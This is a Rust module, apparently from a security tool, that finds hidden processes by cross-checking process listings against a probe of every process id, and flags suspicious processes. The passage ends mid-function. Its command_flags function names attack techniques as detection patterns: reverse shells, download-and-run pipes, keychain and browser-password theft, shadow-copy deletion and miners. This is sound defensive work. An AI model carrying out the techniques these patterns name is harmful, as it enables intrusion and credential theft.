//! Process audit: hidden processes and abnormal behaviour.
//!
//! Hidden processes (cross-view check). Rootkits hide a process by filtering what the usual
//! listing calls return, but the process still answers when asked for by its id. So the audit
//! takes several independent views and compares them:
//! - listings: `ps`, the system's own process list (libproc on macOS, `/proc` on Linux,
//!   NtQuerySystemInformation on Windows) and, on Windows, Toolhelp32 and EnumProcesses;
//! - a probe of every possible process id (`kill(pid, 0)` on macOS/Linux, `OpenProcess` on Windows).
//!
//! A process the probe finds but every listing leaves out is hidden. One that only some listings
//! show is a disagreement. Processes start and exit all the time, so every suspect is checked a
//! second time before it's reported; Linux thread ids (which also answer the probe) and exited
//! Windows processes still held open by a handle are filtered out.
//!
//! Abnormal behaviour: `assess` checks each running process against simple, explainable rules
//! (deleted executable, temp or hidden folder, system-process look-alike, library injection,
//! shell launched by a browser or document app, download-and-run command lines, miners...).

use serde::Serialize;
use std::collections::{BTreeSet, HashMap, HashSet};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
use sysinfo::{Pid, ProcessRefreshKind, ProcessStatus, ProcessesToUpdate, System, UpdateKind};

use crate::network::{Flag, Severity, SignatureInfo};

#[derive(Debug, Serialize, Clone)]
#[serde(rename_all = "camelCase")]
pub struct ProcessView {
    pub name: String,
    pub detail: String,
    pub count: usize,
}

#[derive(Debug, Serialize, Clone)]
#[serde(rename_all = "camelCase")]
pub struct HiddenProcess {
    pub pid: u32,
    pub name: Option<String>,
    pub exe_path: Option<String>,
    pub seen_by: Vec<String>,
    pub missing_from: Vec<String>,
    /// High: missing from every listing. Medium: the listings disagree.
    pub severity: Severity,
    pub message: String,
}

#[derive(Debug, Serialize, Clone)]
#[serde(rename_all = "camelCase")]
pub struct ProcessFinding {
    pub pid: u32,
    pub parent_pid: Option<u32>,
    pub name: String,
    pub exe_path: Option<String>,
    pub parent_name: Option<String>,
    pub command_line: String,
    pub user_id: Option<u32>,
    pub cpu_percent: f32,
    pub started_ms: u64,
    pub signature: Option<SignatureInfo>,
    pub severity: Severity,
    pub flags: Vec<Flag>,
}

#[derive(Debug, Serialize, Clone, Default)]
#[serde(rename_all = "camelCase")]
pub struct ProcessAudit {
    pub supported: bool,
    pub scanned_at_ms: u64,
    pub duration_ms: u64,
    pub process_count: usize,
    /// How many processes each view saw (the probe included).
    pub views: Vec<ProcessView>,
    pub hidden: Vec<HiddenProcess>,
    /// Worst first.
    pub findings: Vec<ProcessFinding>,
    /// Machine-wide findings (a preload file, an injected library for every app...).
    pub system_flags: Vec<Flag>,
    pub error: Option<String>,
}

// ---------- abnormal behaviour (pure, unit-tested) ----------

/// What `assess` looks at for one process.
#[derive(Debug, Clone, Default)]
pub struct ProcInfo {
    pub pid: u32,
    pub ppid: Option<u32>,
    pub name: String,
    pub exe: Option<String>,
    /// The executable file is gone (deleted or replaced while running).
    pub exe_deleted: bool,
    pub cmd: String,
    /// Only the library-injection variables (DYLD_INSERT_LIBRARIES, LD_PRELOAD), with values.
    pub injection_env: Vec<(String, String)>,
    pub uid: Option<u32>,
    /// Share of one core.
    pub cpu: f32,
}

pub struct Ctx {
    pub os: &'static str,
    pub home: Option<String>,
}

impl Ctx {
    pub fn current() -> Self {
        Ctx {
            os: std::env::consts::OS,
            home: dirs::home_dir().map(|h| h.to_string_lossy().to_string()),
        }
    }
}

fn flag(code: &'static str, severity: Severity, message: impl Into<String>) -> Flag {
    Flag {
        code,
        severity,
        message: message.into(),
    }
}

pub fn rank(s: &Severity) -> u8 {
    match s {
        Severity::Info => 0,
        Severity::Medium => 1,
        Severity::High => 2,
    }
}

/// Lower-cased base name without `.exe`, for name comparisons on every platform.
pub(crate) fn base_name(name: &str) -> String {
    let n = name
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(name)
        .to_lowercase();
    n.strip_suffix(".exe").map(str::to_string).unwrap_or(n)
}

/// System process names and the folders their real executables live in.
fn system_names(os: &str) -> &'static [(&'static str, &'static [&'static str])] {
    const SYS: &[&str] = &[
        "/system/",
        "/usr/libexec/",
        "/usr/sbin/",
        "/usr/bin/",
        "/sbin/",
        "/bin/",
    ];
    const LINUX: &[&str] = &[
        "/usr/lib/",
        "/lib/",
        "/usr/sbin/",
        "/usr/bin/",
        "/sbin/",
        "/bin/",
        "/usr/libexec/",
    ];
    const WIN32: &[&str] = &["c:\\windows\\system32\\", "c:\\windows\\syswow64\\"];
    const WIN: &[&str] = &["c:\\windows\\"];
    match os {
        "macos" => &[
            ("launchd", SYS),
            ("windowserver", SYS),
            ("loginwindow", SYS),
            ("finder", SYS),
            ("systemuiserver", SYS),
            ("coreaudiod", SYS),
            ("trustd", SYS),
            ("securityd", SYS),
            ("opendirectoryd", SYS),
            ("configd", SYS),
            ("cfprefsd", SYS),
            ("mds_stores", SYS),
            ("mdworker", SYS),
            ("syslogd", SYS),
            ("sshd", SYS),
            ("kernel_task", SYS),
        ],
        "linux" => &[
            ("systemd", LINUX),
            ("sshd", LINUX),
            ("cron", LINUX),
            ("crond", LINUX),
            ("init", LINUX),
            ("dbus-daemon", LINUX),
            ("rsyslogd", LINUX),
            ("polkitd", LINUX),
            ("networkmanager", LINUX),
        ],
        "windows" => &[
            ("svchost", WIN32),
            ("lsass", WIN32),
            ("csrss", WIN32),
            ("winlogon", WIN32),
            ("services", WIN32),
            ("smss", WIN32),
            ("wininit", WIN32),
            ("spoolsv", WIN32),
            ("taskhostw", WIN32),
            ("dllhost", WIN32),
            ("conhost", WIN32),
            ("rundll32", WIN32),
            ("explorer", WIN),
        ],
        _ => &[],
    }
}

/// Classic edit distance, for look-alike names (svch0st, lsasss, launchdd).
fn edit_distance(a: &str, b: &str) -> usize {
    let b: Vec<char> = b.chars().collect();
    let mut prev: Vec<usize> = (0..=b.len()).collect();
    for (i, ca) in a.chars().enumerate() {
        let mut cur = vec![i + 1];
        for (j, cb) in b.iter().enumerate() {
            cur.push(
                (prev[j] + usize::from(ca != *cb))
                    .min(prev[j + 1] + 1)
                    .min(cur[j] + 1),
            );
        }
        prev = cur;
    }
    prev[b.len()]
}

/// Developer tools that normally run from hidden folders in the home folder.
const DEV_DOT_DIRS: &[&str] = &[
    ".vscode",
    ".vscode-insiders",
    ".vscode-server",
    ".cursor",
    ".windsurf",
    ".cargo",
    ".rustup",
    ".npm",
    ".nvm",
    ".volta",
    ".fnm",
    ".bun",
    ".deno",
    ".local",
    ".pyenv",
    ".rbenv",
    ".gem",
    ".asdf",
    ".sdkman",
    ".gradle",
    ".m2",
    ".conda",
    ".pixi",
    ".cache",
    ".docker",
    ".orbstack",
    ".lima",
    ".colima",
    ".rd",
    ".kube",
    ".claude",
    ".codex",
    ".dotnet",
    ".nix-profile",
    ".ollama",
    ".swiftpm",
    ".antigravity",
    ".kiro",
    ".zed",
    ".nuget",
    ".juliaup",
    ".ghcup",
    ".opam",
    ".elan",
    ".foundry",
    ".pnpm",
];

const TEMP_DIRS: &[&str] = &[
    "/tmp/",
    "/private/tmp/",
    "/var/tmp/",
    "/private/var/tmp/",
    "/dev/shm/",
    "/run/user/",
];

/// Where an executable lives, when that's unusual: temp/download folders, hidden folders.
fn location_flags(exe: &str, ctx: &Ctx, out: &mut Vec<Flag>) {
    let lower = exe.to_lowercase();
    let home = ctx.home.as_deref().map(str::to_lowercase);
    let in_home = home.as_deref().is_some_and(|h| lower.starts_with(h));

    if ctx.os == "windows" {
        if [
            "\\appdata\\local\\temp\\",
            "\\windows\\temp\\",
            "\\users\\public\\",
            "\\$recycle.bin\\",
        ]
        .iter()
        .any(|d| lower.contains(d))
        {
            out.push(flag(
                "temp-folder",
                Severity::High,
                "Runs from a temporary or public folder, where malware drops its programs",
            ));
        } else if lower.contains("\\downloads\\") {
            out.push(flag(
                "downloads-folder",
                Severity::Medium,
                "Runs straight from the Downloads folder",
            ));
        }
    } else if TEMP_DIRS.iter().any(|d| lower.starts_with(d))
        || (lower.starts_with("/private/var/folders/") && lower.contains("/t/"))
    {
        out.push(flag(
            "temp-folder",
            Severity::High,
            "Runs from a temporary folder, where malware drops its programs",
        ));
    } else if lower.contains("/apptranslocation/") {
        out.push(flag("translocated", Severity::Info, "A downloaded app run without moving it to Applications (macOS runs it from a random folder)"));
    } else if in_home && lower.contains("/downloads/") {
        out.push(flag(
            "downloads-folder",
            Severity::Medium,
            "Runs straight from the Downloads folder",
        ));
    } else if in_home && lower.contains("/library/caches/") {
        out.push(flag(
            "cache-folder",
            Severity::Medium,
            "Runs from a cache folder, an unusual place for a program",
        ));
    }

    // Hidden: a file name starting with a dot, or a dot-folder that isn't a known developer tool.
    let file = exe.rsplit(['/', '\\']).next().unwrap_or(exe);
    if file.starts_with('.') && file.len() > 1 {
        out.push(flag(
            "hidden-file",
            Severity::High,
            "The program file is hidden (its name starts with a dot)",
        ));
    } else if in_home {
        let rest = &exe[ctx.home.as_deref().unwrap_or("").len()..];
        if let Some(dir) = rest
            .split(['/', '\\'])
            .find(|c| c.starts_with('.') && c.len() > 1)
        {
            if !DEV_DOT_DIRS.contains(&dir.to_lowercase().as_str()) {
                out.push(flag(
                    "hidden-folder",
                    Severity::Medium,
                    format!("Runs from the hidden folder ~/{dir}"),
                ));
            }
        }
    }
}

const SHELLS: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "fish",
    "ksh",
    "csh",
    "tcsh",
    "python",
    "python3",
    "perl",
    "ruby",
    "osascript",
    "curl",
    "wget",
    "powershell",
    "pwsh",
    "cmd",
    "wscript",
    "cscript",
    "mshta",
    "rundll32",
    "regsvr32",
];

/// Apps that open untrusted documents and pages: a shell under them is how many attacks start.
pub(crate) fn is_document_app(name: &str) -> bool {
    let n = base_name(name);
    const APPS: &[&str] = &[
        "safari",
        "google chrome",
        "chrome",
        "firefox",
        "microsoft edge",
        "msedge",
        "brave browser",
        "brave",
        "arc",
        "opera",
        "vivaldi",
        "microsoft word",
        "microsoft excel",
        "microsoft powerpoint",
        "microsoft outlook",
        "winword",
        "excel",
        "powerpnt",
        "outlook",
        "mail",
        "messages",
        "preview",
        "acrobat",
        "acrord32",
        "adobe acrobat",
        "adobe acrobat reader",
        "thunderbird",
        "pages",
        "numbers",
        "keynote",
        "libreoffice",
        "soffice",
    ];
    APPS.contains(&n.as_str())
        || n.starts_with("google chrome helper")
        || n.starts_with("microsoft edge helper")
        || n.starts_with("brave browser helper")
}

pub(crate) fn is_shell(name: &str) -> bool {
    let n = base_name(name);
    SHELLS.contains(&n.as_str())
        || (n.starts_with("python3.") && n[8..].chars().all(|c| c.is_ascii_digit()))
}

const MINERS: &[&str] = &[
    "xmrig",
    "xmr-stak",
    "minerd",
    "cpuminer",
    "nbminer",
    "t-rex",
    "lolminer",
    "ethminer",
    "phoenixminer",
    "nanominer",
    "gminer",
    "teamredminer",
    "srbminer",
];

/// Command lines that download-and-run, open a reverse shell, steal credentials or turn off protections.
fn command_flags(cmd: &str, out: &mut Vec<Flag>) {
    let c = cmd.to_lowercase();
    // Piped into a shell or interpreter: the first word after a `|` (not `||`) is one. Substrings
    // aren't enough: `rg 'a|shell'` or `jq .x | base64 -d | rg y` only search text.
    let pipes_to_shell = c.replace("||", "\u{0}").split('|').skip(1).any(|seg| {
        let mut words = seg.split_whitespace().map(|w| w.trim_matches(|ch| "\"'`(".contains(ch)));
        let mut first = words.next().unwrap_or("");
        while matches!(first, "sudo" | "env" | "exec" | "nohup" | "command") || first.contains('=') {
            first = words.next().unwrap_or("");
        }
        let name = first.rsplit(['/', '\\']).next().unwrap_or(first);
        matches!(name, "sh" | "bash" | "zsh" | "dash" | "ksh" | "fish" | "python" | "python2" | "python3" | "perl" | "ruby" | "node" | "php" | "osascript" | "powershell" | "pwsh" | "iex")
            || (name.starts_with("python3.") && name[8..].chars().all(|ch| ch.is_ascii_digit()))
    });
    // `sh -c "$(curl …)"`, `bash <(curl …)`: fetched and run without a pipe.
    let runs_fetched = ["$(curl", "$(wget", "`curl", "`wget", "<(curl", "<(wget"].iter().any(|p| c.contains(p));
    let eval_word = c.split(|ch: char| !ch.is_ascii_alphanumeric() && ch != '-').any(|w| w == "eval");
    let has = |s: &str| c.contains(s);
    // netcat as a command of its own, not "nc " inside another word ("inc and", "sync ").
    let netcat = c
        .split(|ch: char| ch.is_whitespace() || ";|&()'\"`".contains(ch))
        .any(|w| matches!(w.rsplit(['/', '\\']).next().unwrap_or(w), "nc" | "ncat" | "netcat" | "nc.exe" | "ncat.exe"));

    if (has("curl ") || has("wget ")) && (pipes_to_shell || runs_fetched) {
        out.push(flag(
            "download-and-run",
            Severity::High,
            "Downloads a script and runs it in one command",
        ));
    }
    if has("base64")
        && (has(" -d") || has("--decode"))
        && (pipes_to_shell || eval_word)
    {
        out.push(flag(
            "encoded-script",
            Severity::High,
            "Decodes a hidden (base64) script and runs it",
        ));
    }
    if has("/dev/tcp/")
        || has("/dev/udp/")
        || (has("bash -i") && has(">&"))
        || has("mkfifo") && (netcat || has("/bin/sh"))
        || (netcat && (has(" -e ") || has(" -c ")))
        || (has("socat") && has("exec:"))
        || ((has("python") || has("perl") || has("ruby") || has("php"))
            && has("socket")
            && (has("pty") || has("subprocess") || has("/bin/sh") || has("exec")))
    {
        out.push(flag(
            "reverse-shell",
            Severity::High,
            "Looks like a reverse shell: hands a command prompt to a remote machine",
        ));
    }
    if has("osascript") && (has("display dialog") && (has("password") || has("hidden answer"))) {
        out.push(flag(
            "password-prompt",
            Severity::High,
            "Shows a fake dialog asking for a password (common in Mac password stealers)",
        ));
    }
    if has("security ")
        && (has("dump-keychain") || has("find-generic-password") || has("find-internet-password"))
    {
        out.push(flag(
            "keychain-access",
            Severity::High,
            "Reads saved passwords from the keychain",
        ));
    }
    if has("sqlite3")
        && (has("cookies") || has("login data") || has("logins.json") || has("web data"))
    {
        out.push(flag(
            "browser-data",
            Severity::High,
            "Reads a browser's cookies or saved passwords",
        ));
    }
    if has("xattr") && has("com.apple.quarantine") && (has(" -d") || has(" -r"))
        || has("spctl --master-disable")
        || has("spctl --global-disable")
    {
        out.push(flag(
            "disables-protection",
            Severity::Medium,
            "Turns off macOS download protection (quarantine / Gatekeeper)",
        ));
    }
    if (has("powershell") || has("pwsh"))
        && (has(" -enc ")
            || has(" -e ") && has("==")
            || has("-encodedcommand")
            || has("frombase64string"))
    {
        out.push(flag(
            "encoded-script",
            Severity::High,
            "Runs an encoded (hidden) PowerShell script",
        ));
    }
    if (has("iex") || has("invoke-expression"))
        && (has("downloadstring")
            || has("invoke-webrequest")
            || has("iwr ")
            || has("net.webclient"))
    {
        out.push(flag(
            "download-and-run",
            Severity::High,
            "Downloads a PowerShell script and runs it in memory",
        ));
    }
    if (has("powershell") || has("pwsh")) && has("-windowstyle hidden") {
        out.push(flag(
            "hidden-window",
            Severity::Medium,
            "Runs PowerShell in a hidden window",
        ));
    }
    if has("vssadmin") && has("delete shadows")
        || has("wmic shadowcopy delete")
        || has("bcdedit") && has("recoveryenabled no")
    {
        out.push(flag(
            "ransomware-prep",
            Severity::High,
            "Deletes backups or recovery options (a step ransomware takes before encrypting)",
        ));
    }
    if has("stratum+tcp://") || has("stratum+ssl://") || has("--donate-level") {
        out.push(flag(
            "miner",
            Severity::High,
            "Connects to a cryptocurrency mining pool",
        ));
    }
}

fn is_system_location(exe: &str, os: &str) -> bool {
    let l = exe.to_lowercase();
    match os {
        "macos" => ["/system/", "/usr/", "/bin/", "/sbin/", "/library/apple/"]
            .iter()
            .any(|p| l.starts_with(p)),
        "linux" => [
            "/usr/",
            "/bin/",
            "/sbin/",
            "/lib/",
            "/lib64/",
            "/opt/",
            "/snap/",
            "/nix/store/",
        ]
        .iter()
        .any(|p| l.starts_with(p)),
        "windows" => l.starts_with("c:\\windows\\") || l.starts_with("c:\\program files"),
        _ => false,
    }
}

/// Why this process looks abnormal; empty when nothing stands out.
pub fn assess(p: &ProcInfo, parent: Option<&ProcInfo>, ctx: &Ctx) -> Vec<Flag> {
    let mut out = Vec::new();
    let name = base_name(&p.name);

    if let Some(exe) = &p.exe {
        location_flags(exe, ctx, &mut out);
        let risky_place = out.iter().any(|f| f.severity != Severity::Info);

        if p.exe_deleted {
            if risky_place {
                out.push(flag(
                    "deleted-executable",
                    Severity::High,
                    "Its program file was deleted after it started, a common way to hide malware",
                ));
            } else if !is_system_location(exe, ctx.os)
                && ctx.home.as_deref().is_some_and(|h| exe.starts_with(h))
            {
                out.push(flag("deleted-executable", Severity::Medium, "Its program file was deleted or rebuilt after it started. Normal if you just rebuilt or updated it; malware also deletes itself to hide"));
            } else {
                out.push(flag("deleted-executable", Severity::Info, "Running an older copy whose file was replaced, usually by an update. Restart it to use the new version"));
            }
        }

        // A system process name, but not the system's executable. The iOS/watchOS simulators run
        // their own copies of system daemons from a runtime root that mirrors the system layout.
        let exe_lower = exe.to_lowercase();
        let exe_lower = match exe_lower.split_once("/runtimeroot/") {
            Some((root, rest))
                if root.starts_with("/library/developer/coresimulator/")
                    || root.starts_with("/applications/xcode") =>
            {
                format!("/{rest}")
            }
            _ => exe_lower,
        };
        let exe_base = base_name(exe);
        for (sys, dirs) in system_names(ctx.os) {
            let matches_name = name == *sys || exe_base == *sys;
            if matches_name && !dirs.iter().any(|d| exe_lower.starts_with(d)) {
                out.push(flag(
                    "masquerading",
                    Severity::High,
                    format!("Named like the system process \"{sys}\" but runs from {exe}"),
                ));
                break;
            }
            if sys.len() >= 5
                && !matches_name
                && (edit_distance(&exe_base, sys) == 1 || edit_distance(&name, sys) == 1)
                && !is_system_location(exe, ctx.os)
            {
                out.push(flag(
                    "look-alike-name",
                    Severity::High,
                    format!(
                        "Its name looks like the system process \"{sys}\" with one letter changed"
                    ),
                ));
                break;
            }
        }

        // Linux: a user program pretending to be a kernel thread ("[kworker/0:1]").
        if ctx.os == "linux" && (p.cmd.starts_with('[') && p.cmd.trim_end().ends_with(']')) {
            out.push(flag(
                "fake-kernel-thread",
                Severity::High,
                "Disguised as a kernel thread, but it's a normal program",
            ));
        }

        if p.uid == Some(0)
            && ctx.os != "windows"
            && (risky_place
                || ctx.home.as_deref().is_some_and(|h| exe.starts_with(h))
                || exe.starts_with("/Users/")
                || exe.starts_with("/home/"))
        {
            out.push(flag(
                "root-from-user-folder",
                Severity::High,
                "Runs as root (full control of the computer) from a user or temporary folder",
            ));
        }
    }

    for (var, value) in &p.injection_env {
        let tooling = value.contains("/Applications/Xcode")
            || value.starts_with("/usr/lib/")
            || value.contains("/Library/Developer/");
        out.push(flag(
            "library-injection",
            if tooling {
                Severity::Info
            } else {
                Severity::High
            },
            format!(
                "{var} loads {value} into it{}",
                if tooling {
                    " (developer tools do this while debugging)"
                } else {
                    ", a way to spy on or change a program"
                }
            ),
        ));
    }

    if let Some(parent) = parent {
        if is_shell(&p.name) && is_document_app(&parent.name) {
            out.push(flag("shell-from-document-app", Severity::High, format!("{} was started by {}: a browser or document app opening a command shell is how many attacks begin", p.name, parent.name)));
        }
    }

    command_flags(&p.cmd, &mut out);

    if MINERS.iter().any(|m| name.contains(m)) {
        out.push(flag(
            "miner",
            Severity::High,
            "Named like a cryptocurrency miner",
        ));
    } else if p.cpu >= 80.0 && out.iter().any(|f| f.severity != Severity::Info) {
        out.push(flag(
            "high-cpu",
            Severity::Medium,
            format!(
                "Uses {:.0}% of a CPU core while also looking suspicious (miners do this)",
                p.cpu
            ),
        ));
    }

    // One flag per code, the worst kept.
    let mut seen: HashMap<&'static str, usize> = HashMap::new();
    let mut unique: Vec<Flag> = Vec::new();
    for f in out {
        match seen.get(f.code) {
            Some(&i) if rank(&unique[i].severity) >= rank(&f.severity) => {}
            Some(&i) => unique[i] = f,
            None => {
                seen.insert(f.code, unique.len());
                unique.push(f);
            }
        }
    }
    unique
}

// ---------- hidden processes ----------

struct Listing {
    name: String,
    detail: String,
    pids: HashSet<u32>,
}

/// Finds the processes the probe sees but listings don't. Returns the views (for counts) and the suspects.
fn cross_view(sys_pids: &HashSet<u32>) -> (Vec<ProcessView>, Vec<HiddenProcess>) {
    let first = listings(sys_pids);
    let probed = probe_all();
    let mut views: Vec<ProcessView> = first
        .iter()
        .map(|l| ProcessView {
            name: l.name.clone(),
            detail: l.detail.clone(),
            count: l.pids.len(),
        })
        .collect();
    views.push(ProcessView {
        name: "Direct probe".into(),
        detail: probe_detail().into(),
        count: probed.len(),
    });
    if first.is_empty() {
        return (views, Vec::new());
    }

    let suspects = |lists: &[Listing],
                    candidates: &mut dyn Iterator<Item = u32>|
     -> Vec<(u32, Vec<String>, Vec<String>)> {
        candidates
            .filter_map(|pid| {
                let (seen, missing): (Vec<&Listing>, Vec<&Listing>) =
                    lists.iter().partition(|l| l.pids.contains(&pid));
                (!missing.is_empty()).then(|| {
                    (
                        pid,
                        seen.iter().map(|l| l.name.clone()).collect(),
                        missing.iter().map(|l| l.name.clone()).collect(),
                    )
                })
            })
            .collect()
    };
    let round1 = suspects(&first, &mut probed.iter().copied());
    if round1.is_empty() {
        return (views, Vec::new());
    }

    // Processes come and go between views: ask again and keep only what's still off the listings.
    std::thread::sleep(Duration::from_millis(400));
    let mut sys = System::new();
    sys.refresh_processes(ProcessesToUpdate::All, true);
    let second = listings(&sys.processes().keys().map(|p| p.as_u32()).collect());
    let zombies = zombie_pids();
    let round2: HashMap<u32, (Vec<String>, Vec<String>)> = suspects(
        &second,
        &mut round1
            .iter()
            .map(|s| s.0)
            .filter(|pid| probe(*pid) && !zombies.contains(pid)),
    )
    .into_iter()
    .map(|(p, s, m)| (p, (s, m)))
    .collect();

    let mut hidden = Vec::new();
    for (pid, _, missing1) in round1 {
        let Some((seen, missing2)) = round2.get(&pid) else {
            continue;
        };
        // Missing from the same listing both times.
        let missing: Vec<String> = missing2
            .iter()
            .filter(|m| missing1.contains(m))
            .cloned()
            .collect();
        if missing.is_empty() {
            continue;
        }
        let all = seen.is_empty();
        let (name, exe_path) = describe_pid(pid);
        hidden.push(HiddenProcess {
            pid,
            name,
            exe_path,
            seen_by: seen.clone(),
            message: if all {
                "Answers when asked for directly, but every process listing leaves it out: the way rootkits hide a process".into()
            } else {
                format!("Left out of {} while {} show it", missing.join(", "), seen.join(", "))
            },
            missing_from: missing,
            severity: if all { Severity::High } else { Severity::Medium },
        });
    }
    (views, hidden)
}

fn ps_listing() -> Option<Listing> {
    let out = run_quiet(
        "ps",
        &if std::env::consts::OS == "macos" {
            vec!["-axo", "pid="]
        } else {
            vec!["-eo", "pid="]
        },
    )?;
    let pids: HashSet<u32> = out.lines().filter_map(|l| l.trim().parse().ok()).collect();
    (!pids.is_empty()).then(|| Listing {
        name: "ps".into(),
        detail: "the ps command".into(),
        pids,
    })
}

/// Zombies (exited, waiting for their parent) show in some views and not others; they aren't hidden.
fn zombie_pids() -> HashSet<u32> {
    if std::env::consts::OS == "windows" {
        return HashSet::new();
    }
    let args: &[&str] = if std::env::consts::OS == "macos" {
        &["-axo", "pid=,stat="]
    } else {
        &["-eo", "pid=,stat="]
    };
    run_quiet("ps", args)
        .map(|out| {
            out.lines()
                .filter_map(|l| {
                    let mut it = l.split_whitespace();
                    let pid = it.next()?.parse().ok()?;
                    it.next()?.starts_with('Z').then_some(pid)
                })
                .collect()
        })
        .unwrap_or_default()
}

fn run_quiet(program: &str, args: &[&str]) -> Option<String> {
    let mut cmd = std::process::Command::new(program);
    cmd.args(args)
        .stdin(std::process::Stdio::null())
        .stderr(std::process::Stdio::null());
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        cmd.creation_flags(0x0800_0000); // CREATE_NO_WINDOW
    }
    let out = cmd.output().ok()?;
    out.status
        .success()
        .then(|| String::from_utf8_lossy(&out.stdout).to_string())
}

fn listings(sys_pids: &HashSet<u32>) -> Vec<Listing> {
    let mut v = Vec::new();
    let sys_detail = match std::env::consts::OS {
        "macos" => "macOS process list (libproc)",
        "linux" => "the /proc folder",
        "windows" => "NtQuerySystemInformation",
        _ => "system list",
    };
    v.push(Listing {
        name: "System list".into(),
        detail: sys_detail.into(),
        pids: sys_pids.clone(),
    });
    if std::env::consts::OS != "windows" {
        v.extend(ps_listing());
    }
    v.extend(platform::extra_listings());
    v
}

fn probe_detail() -> &'static str {
    match std::env::consts::OS {
        "windows" => "OpenProcess on every possible process id",
        _ => "kill(pid, 0) on every possible process id",
    }
}

fn probe_all() -> BTreeSet<u32> {
    platform::probe_range().filter(|pid| probe(*pid)).collect()
}

fn probe(pid: u32) -> bool {
    platform::probe(pid)
}

fn describe_pid(pid: u32) -> (Option<String>, Option<String>) {
    platform::describe(pid)
}

#[cfg(unix)]
mod platform {
    use super::Listing;

    pub fn probe_range() -> std::ops::RangeInclusive<u32> {
        if std::env::consts::OS == "linux" {
            let max = std::fs::read_to_string("/proc/sys/kernel/pid_max")
                .ok()
                .and_then(|s| s.trim().parse().ok())
                .unwrap_or(4_194_304u32);
            1..=max.min(4_194_304)
        } else {
            1..=99_999 // macOS PID_MAX
        }
    }

    pub fn probe(pid: u32) -> bool {
        // SAFETY: signal 0 only checks that the process exists; nothing is sent.
        let rc = unsafe { libc::kill(pid as libc::pid_t, 0) };
        let exists = rc == 0 || std::io::Error::last_os_error().raw_os_error() == Some(libc::EPERM);
        if !exists {
            return false;
        }
        if std::env::consts::OS == "linux" {
            // Thread ids answer too; only a thread group leader is a process.
            if let Ok(status) = std::fs::read_to_string(format!("/proc/{pid}/status")) {
                if let Some(tgid) = status.lines().find_map(|l| l.strip_prefix("Tgid:")) {
                    return tgid.trim().parse::<u32>().ok() == Some(pid);
                }
            }
        }
        true
    }

    pub fn extra_listings() -> Vec<Listing> {
        Vec::new()
    }

    pub fn describe(pid: u32) -> (Option<String>, Option<String>) {
        if std::env::consts::OS == "linux" {
            let name = std::fs::read_to_string(format!("/proc/{pid}/comm"))
                .ok()
                .map(|s| s.trim().to_string());
            let exe = std::fs::read_link(format!("/proc/{pid}/exe"))
                .ok()
                .map(|p| p.to_string_lossy().to_string());
            return (name, exe);
        }
        let out = super::run_quiet("ps", &["-p", &pid.to_string(), "-o", "comm="]);
        let path = out.map(|s| s.trim().to_string()).filter(|s| !s.is_empty());
        (
            path.as_deref()
                .map(|p| p.rsplit('/').next().unwrap_or(p).to_string()),
            path,
        )
    }
}

#[cfg(windows)]
mod platform {
    use super::Listing;
    use std::collections::HashSet;
    use windows_sys::Win32::Foundation::{
        CloseHandle, GetLastError, ERROR_ACCESS_DENIED, INVALID_HANDLE_VALUE, STILL_ACTIVE,
    };
    use windows_sys::Win32::System::Diagnostics::ToolHelp::{
        CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W,
        TH32CS_SNAPPROCESS,
    };
    use windows_sys::Win32::System::ProcessStatus::K32EnumProcesses;
    use windows_sys::Win32::System::Threading::{
        GetExitCodeProcess, OpenProcess, QueryFullProcessImageNameW, PROCESS_NAME_WIN32,
        PROCESS_QUERY_LIMITED_INFORMATION,
    };

    pub fn probe_range() -> impl Iterator<Item = u32> {
        (8..=1u32 << 20).step_by(4)
    }

    pub fn probe(pid: u32) -> bool {
        // SAFETY: plain Win32 calls; the handle is closed before returning.
        unsafe {
            let h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, 0, pid);
            if h.is_null() {
                return GetLastError() == ERROR_ACCESS_DENIED;
            }
            let mut code = 0u32;
            let ok = GetExitCodeProcess(h, &mut code) != 0;
            CloseHandle(h);
            // An exited process kept alive by someone's handle still opens; it isn't running.
            !ok || code != STILL_ACTIVE as u32
        }
    }

    pub fn extra_listings() -> Vec<Listing> {
        let mut v = Vec::new();
        // SAFETY: Toolhelp32 snapshot, walked and closed here.
        unsafe {
            let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if snap != INVALID_HANDLE_VALUE {
                let mut pids = HashSet::new();
                let mut entry: PROCESSENTRY32W = std::mem::zeroed();
                entry.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
                if Process32FirstW(snap, &mut entry) != 0 {
                    loop {
                        pids.insert(entry.th32ProcessID);
                        if Process32NextW(snap, &mut entry) == 0 {
                            break;
                        }
                    }
                }
                CloseHandle(snap);
                v.push(Listing {
                    name: "Toolhelp32".into(),
                    detail: "CreateToolhelp32Snapshot".into(),
                    pids,
                });
            }
            let mut buf = vec![0u32; 16384];
            let mut needed = 0u32;
            if K32EnumProcesses(buf.as_mut_ptr(), (buf.len() * 4) as u32, &mut needed) != 0 {
                buf.truncate(needed as usize / 4);
                v.push(Listing {
                    name: "EnumProcesses".into(),
                    detail: "the PSAPI process list".into(),
                    pids: buf.into_iter().collect(),
                });
            }
        }
        v
    }

    pub fn describe(pid: u32) -> (Option<String>, Option<String>) {
        // SAFETY: as in `probe`.
        unsafe {
            let h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, 0, pid);
            if h.is_null() {
                return (None, None);
            }
            let mut buf = [0u16; 1024];
            let mut len = buf.len() as u32;
            let ok =
                QueryFullProcessImageNameW(h, PROCESS_NAME_WIN32, buf.as_mut_ptr(), &mut len) != 0;
            CloseHandle(h);
            if !ok {
                return (None, None);
            }
            let path = String::from_utf16_lossy(&buf[..len as usize]);
            (
                Some(path.rsplit('\\').next().unwrap_or(&path).to_string()),
                Some(path),
            )
        }
    }
}

// ---------- the audit ----------

fn now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

#[cfg(unix)]
pub(crate) fn uid_of(p: &sysinfo::Process) -> Option<u32> {
    p.user_id().map(|u| **u)
}
#[cfg(not(unix))]
pub(crate) fn uid_of(_: &sysinfo::Process) -> Option<u32> {
    None
}

fn exe_deleted(pid: u32, exe: Option<&std::path::Path>) -> bool {
    if std::env::consts::OS == "linux" {
        return std::fs::read_link(format!("/proc/{pid}/exe"))
